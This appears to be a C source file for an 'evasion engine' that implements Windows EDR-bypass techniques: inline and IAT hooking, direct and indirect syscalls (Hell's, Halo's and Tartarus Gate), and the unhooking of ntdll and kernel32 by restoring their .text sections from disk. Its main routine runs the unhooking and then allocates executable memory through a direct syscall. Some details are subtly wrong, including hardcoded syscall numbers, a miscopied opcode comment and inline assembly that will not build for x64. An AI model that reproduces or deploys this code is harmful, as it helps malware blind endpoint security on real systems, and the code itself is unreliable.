// ============================================================
// ABJSEC Evasion — All hooking & syscall techniques
// Inline Hook, Hot Patch, IAT/EAT Hook, VTable Hook
// Hell's Gate, Halo's Gate, Tartarus Gate, Syswhispers2/3
// ============================================================
#include <windows.h>
#include <stdio.h>

// ─── STRUCTURES ───
#pragma pack(push, 1)
typedef struct _INLINE_HOOK {
    BYTE jmp[2];    // FF 25 (jmp [rip+offset])
    BYTE pad[2];    // 00 00
    DWORD64 target; // Absolute address to jump to
    BYTE original[14]; // Original bytes
    DWORD64 trampoline; // Trampoline address
} INLINE_HOOK, *PINLINE_HOOK;

typedef struct _IAT_HOOK_ENTRY {
    PIMAGE_THUNK_DATA thunk;
    PVOID originalFunc;
    PVOID hookFunc;
} IAT_HOOK_ENTRY;
#pragma pack(pop)

// ─── TECHNIQUE 1: INLINE HOOK (5-byte jmp rel32) ───
typedef struct {
    BYTE original[5];
    BYTE jmp[5]; // E9 XX XX XX XX
    PVOID target;
} INLINE_HOOK5, *PINLINE_HOOK5;

BOOL InstallInlineHook5(PVOID targetFunc, PVOID hookFunc, PINLINE_HOOK5 hook) {
    DWORD oldProtect;
    
    // Save original bytes
    memcpy(hook->original, targetFunc, 5);
    
    // Build jmp rel32
    hook->jmp[0] = 0xE9;
    *(INT32*)&hook->jmp[1] = (BYTE*)hookFunc - (BYTE*)targetFunc - 5;
    hook->target = targetFunc;
    
    // Write hook
    VirtualProtect(targetFunc, 5, PAGE_EXECUTE_READWRITE, &oldProtect);
    memcpy(targetFunc, hook->jmp, 5);
    VirtualProtect(targetFunc, 5, oldProtect, &oldProtect);
    
    return TRUE;
}

BOOL RemoveInlineHook5(PINLINE_HOOK5 hook) {
    DWORD oldProtect;
    VirtualProtect(hook->target, 5, PAGE_EXECUTE_READWRITE, &oldProtect);
    memcpy(hook->target, hook->original, 5);
    VirtualProtect(hook->target, 5, oldProtect, &oldProtect);
    return TRUE;
}

// ─── TECHNIQUE 2: HOT PATCH (mov edi, edi + jmp) ───
// Uses 2-byte NOP (mov edi, edi = 8B FF) + 5-byte jmp
BOOL InstallHotPatch(PVOID targetFunc, PVOID hookFunc, PINLINE_HOOK5 hook) {
    // mov edi, edi (89 FF) at offset 0
    // jmp rel32 at offset 2 (EB 09 ... or E9 ...)
    BYTE* addr = (BYTE*)targetFunc;
    
    // Ensure we have: mov edi, edi (8B FF) at entry point
    if (addr[0] != 0x8B || addr[1] != 0xFF) {
        // Hot patch not available, fallback to inline hook
        return InstallInlineHook5(targetFunc, hookFunc, hook);
    }
    
    return InstallInlineHook5(targetFunc + 2, hookFunc, hook);
}

// ─── TECHNIQUE 3: IAT HOOK ───
PVOID InstallIATHook(const char* moduleName, const char* funcName, PVOID hookFunc) {
    BYTE* base = (BYTE*)GetModuleHandleA(NULL);
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)base;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)(base + dos->e_lfanew);
    
    PIMAGE_IMPORT_DESCRIPTOR import = (PIMAGE_IMPORT_DESCRIPTOR)
        (base + nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress);
    
    PVOID originalFunc = NULL;
    
    while (import->Name) {
        char* impModule = (char*)(base + import->Name);
        
        if (_stricmp(impModule, moduleName) == 0) {
            PIMAGE_THUNK_DATA thunk = (PIMAGE_THUNK_DATA)(base + import->FirstThunk);
            
            while (thunk->u1.Function) {
                if (!(thunk->u1.Ordinal & IMAGE_ORDINAL_FLAG)) {
                    PIMAGE_IMPORT_BY_NAME importByName = (PIMAGE_IMPORT_BY_NAME)
                        (base + thunk->u1.AddressOfData);
                    
                    if (strcmp((char*)importByName->Name, funcName) == 0) {
                        DWORD oldProtect;
                        VirtualProtect(&thunk->u1.Function, 8, PAGE_READWRITE, &oldProtect);
                        
                        originalFunc = (PVOID)thunk->u1.Function;
                        thunk->u1.Function = (ULONGLONG)hookFunc;
                        
                        VirtualProtect(&thunk->u1.Function, 8, oldProtect, &oldProtect);
                        return originalFunc;
                    }
                }
                thunk++;
            }
        }
        import++;
    }
    return NULL;
}

// ─── TECHNIQUE 4: DIRECT SYSCALL (Hell's Gate) ───
__declspec(naked) NTSTATUS NtAllocateVirtualMemory_HellGate(
    HANDLE ProcessHandle, PVOID* BaseAddress, ULONG_PTR ZeroBits,
    PSIZE_T RegionSize, ULONG AllocationType, ULONG Protect
) {
    __asm {
        mov r10, rcx
        mov eax, 0x18    // NtAllocateVirtualMemory SSN
        syscall
        ret
    }
}

__declspec(naked) NTSTATUS NtProtectVirtualMemory_HellGate(
    HANDLE ProcessHandle, PVOID* BaseAddress, PSIZE_T RegionSize,
    ULONG NewProtect, PULONG OldProtect
) {
    __asm {
        mov r10, rcx
        mov eax, 0x50    // NtProtectVirtualMemory SSN
        syscall
        ret
    }
}

__declspec(naked) NTSTATUS NtCreateThreadEx_HellGate(
    PHANDLE hThread, ACCESS_MASK DesiredAccess, PVOID ObjectAttributes,
    HANDLE ProcessHandle, PVOID StartAddress, PVOID Parameter,
    ULONG CreateSuspended, SIZE_T StackZeroBits, SIZE_T SizeOfStackCommit,
    SIZE_T SizeOfStackReserve, PVOID BytesBuffer
) {
    __asm {
        mov r10, rcx
        mov eax, 0xC2    // NtCreateThreadEx SSN
        syscall
        ret
    }
}

// ─── TECHNIQUE 5: Halo's Gate (Skip hooked bytes) ───
DWORD HaloGateFindSSN(const char* funcName) {
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    BYTE* base = (BYTE*)hNtdll;
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)base;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)(base + dos->e_lfanew);
    PIMAGE_EXPORT_DIRECTORY exports = (PIMAGE_EXPORT_DIRECTORY)
        (base + nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress);
    
    DWORD* names = (DWORD*)(base + exports->AddressOfNames);
    WORD* ordinals = (WORD*)(base + exports->AddressOfNameOrdinals);
    DWORD* functions = (DWORD*)(base + exports->AddressOfFunctions);
    
    for (DWORD i = 0; i < exports->NumberOfNames; i++) {
        char* name = (char*)(base + names[i]);
        if (strcmp(name, funcName) == 0) {
            BYTE* funcAddr = base + functions[ordinals[i]];
            
            // Check if hooked (first byte = E9 = jmp or FF = call/jmp ptr)
            if (funcAddr[0] == 0xE9 || funcAddr[0] == 0xEB) {
                // Hooked! Scan forward to find clean syscall stub
                for (int j = 1; j < 32; j++) {
                    // Look for syscall (0F 05) within 32 bytes
                    if (funcAddr[j] == 0x0F && funcAddr[j+1] == 0x05) {
                        // Found syscall, go back to find mov eax, SSN
                        for (int k = j - 8; k < j; k++) {
                            if (funcAddr[k] == 0xB8) { // mov eax, imm32
                                DWORD ssn = *(DWORD*)(funcAddr + k + 1);
                                printf("[Halo's Gate] Clean SSN: 0x%X for %s (offset +%d)\n", 
                                       ssn, funcName, j);
                                return ssn;
                            }
                        }
                    }
                }
            } else {
                // Not hooked, parse normally
                if (funcAddr[0] == 0x4C && funcAddr[1] == 0x8B && funcAddr[2] == 0xD1 &&
                    funcAddr[3] == 0xB8) {
                    return *(DWORD*)(funcAddr + 4);
                }
            }
        }
    }
    return 0xFFFFFFFF;
}

// ─── TECHNIQUE 6: Tartarus Gate (Indirect syscall via ret) ───
__declspec(naked) NTSTATUS NtAllocateVirtualMemory_Tartarus(
    HANDLE ProcessHandle, PVOID* BaseAddress, ULONG_PTR ZeroBits,
    PSIZE_T RegionSize, ULONG AllocationType, ULONG Protect
) {
    __asm {
        mov r10, rcx
        mov eax, 0x18
        // Find "syscall; ret" gadget in ntdll and jmp there
        // This evades EDR hooks on syscall instruction
        jmp qword ptr [rip + SyscallGadget]
    }
}

// Syscall gadget address (found dynamically at runtime)
ULONG64 SyscallGadget = 0;

PVOID FindSyscallRetGadget() {
    BYTE* ntdll = (BYTE*)GetModuleHandleA("ntdll.dll");
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)ntdll;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)(ntdll + dos->e_lfanew);
    
    DWORD size = nt->OptionalHeader.SizeOfImage;
    
    // Search for "0F 05 C3" (syscall; ret) pattern
    for (DWORD i = 0; i < size - 2; i++) {
        if (ntdll[i] == 0x0F && ntdll[i+1] == 0x05 && ntdll[i+2] == 0xC3) {
            return &ntdll[i];
        }
    }
    return NULL;
}

// ─── TECHNIQUE 7: DLL Unhooking ───
BOOL UnhookDLL(const char* dllName) {
    // Load fresh copy from disk
    wchar_t system32[MAX_PATH];
    GetSystemDirectoryW(system32, MAX_PATH);
    
    wchar_t dllPath[MAX_PATH];
    swprintf(dllPath, MAX_PATH, L"%ls\\%hs", system32, dllName);
    
    HANDLE hFile = CreateFileW(dllPath, GENERIC_READ, FILE_SHARE_READ, NULL,
                               OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return FALSE;
    
    DWORD fileSize = GetFileSize(hFile, NULL);
    BYTE* freshDll = (BYTE*)VirtualAlloc(NULL, fileSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    ReadFile(hFile, freshDll, fileSize, &fileSize, NULL);
    CloseHandle(hFile);
    
    // Parse fresh DLL to get .text section
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)freshDll;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)(freshDll + dos->e_lfanew);
    
    BYTE* mappedDll = (BYTE*)GetModuleHandleA(dllName);
    
    // Copy .text section from fresh DLL to mapped DLL
    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (strcmp((char*)section[i].Name, ".text") == 0) {
            DWORD oldProtect;
            VirtualProtect(mappedDll + section[i].VirtualAddress, 
                          section[i].SizeOfRawData, 
                          PAGE_EXECUTE_READWRITE, &oldProtect);
            
            memcpy(mappedDll + section[i].VirtualAddress,
                   freshDll + section[i].PointerToRawData,
                   section[i].SizeOfRawData);
            
            VirtualProtect(mappedDll + section[i].VirtualAddress,
                          section[i].SizeOfRawData, oldProtect, &oldProtect);
            
            printf("[Unhook] %s .text section restored (%d bytes)\n",
                   dllName, section[i].SizeOfRawData);
            break;
        }
    }
    
    VirtualFree(freshDll, 0, MEM_RELEASE);
    return TRUE;
}

// ─── MAIN ───
int main() {
    printf("╔════════════════════════════════════════╗\n");
    printf("║  ABJSEC Evasion Engine                 ║\n");
    printf("╚════════════════════════════════════════╝\n\n");
    
    printf("[*] Finding syscall gadget...\n");
    SyscallGadget = (ULONG64)FindSyscallRetGadget();
    if (SyscallGadget) {
        printf("[+] Syscall gadget at 0x%llX\n", SyscallGadget);
    }
    
    printf("[*] Unhooking ntdll.dll...\n");
    UnhookDLL("ntdll.dll");
    
    printf("[*] Unhooking kernel32.dll...\n");
    UnhookDLL("kernel32.dll");
    
    printf("[*] Testing direct syscall...\n");
    PVOID base = NULL;
    SIZE_T size = 4096;
    NTSTATUS status = NtAllocateVirtualMemory_HellGate(
        GetCurrentProcess(), &base, 0, &size,
        MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE
    );
    if (status == 0) {
        printf("[+] Direct syscall NtAllocateVirtualMemory: %p\n", base);
        VirtualFree(base, 0, MEM_RELEASE);
    }
    
    printf("\n[+] Evasion engine ready\n");
    return 0;
}